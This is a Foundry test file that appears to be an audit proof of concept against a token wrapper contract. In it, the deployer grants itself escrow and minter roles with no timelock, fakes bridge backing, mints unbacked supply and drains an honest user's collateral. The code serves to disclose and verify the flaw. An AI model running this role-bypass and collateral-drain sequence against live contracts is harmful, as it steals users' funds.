// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {LXONWrapperSecure} from "../src/LXONWrapperSecure.sol";

contract MockLXON is ERC20 {
    constructor() ERC20("LXON", "LXON") {}
    function mint(address to, uint256 a) external { _mint(to, a); }
}

contract MockTimelock { fallback() external payable {} }

contract PoC_WrapperAdminBypass is Test {
    function test_PoC_deployerBypassesEscrowTimelock() public {
        address admin = makeAddr("admin");
        address alice = makeAddr("alice");       // honest holder
        address attacker = admin;                // compromised or malicious deployer key

        MockLXON lxon = new MockLXON();
        address tl = address(new MockTimelock());
        vm.prank(admin);
        LXONWrapperSecure w = new LXONWrapperSecure(address(lxon), tl, 0);

        // honest user wraps 100 LXON
        lxon.mint(alice, 100e18);
        vm.startPrank(alice);
        lxon.approve(address(w), 100e18);
        w.wrap(100e18);
        vm.stopPrank();

        // the contract's claim: the deployer does NOT hold ESCROW_ROLE
        bytes32 esc = w.ESCROW_ROLE();
        bytes32 mnt = w.MINTER_ROLE();
        assertFalse(w.hasRole(esc, admin));

        // attack: instant, no timelock
        vm.startPrank(admin);
        w.grantRole(esc, admin);
        w.grantRole(mnt, admin);
        w.raiseBridgeEscrow(1_000_000e18);        // fake bridge backing
        w.setMintCeiling(1_000_100e18);           // passes: ceiling <= collateral + fake escrow
        w.mint(attacker, 1_000_000e18);           // unbacked supply
        w.unwrap(100e18);                         // attacker takes the real collateral first
        vm.stopPrank();

        // impact
        assertEq(lxon.balanceOf(attacker), 100e18);          // attacker got Alice's LXON
        assertEq(w.collateralBalance(), 0);
        assertGt(w.totalSupply(), w.collateralBalance());    // supply with no collateral
        vm.prank(alice);
        vm.expectRevert();
        w.unwrap(100e18);                                    // honest user is stuck
    }
}
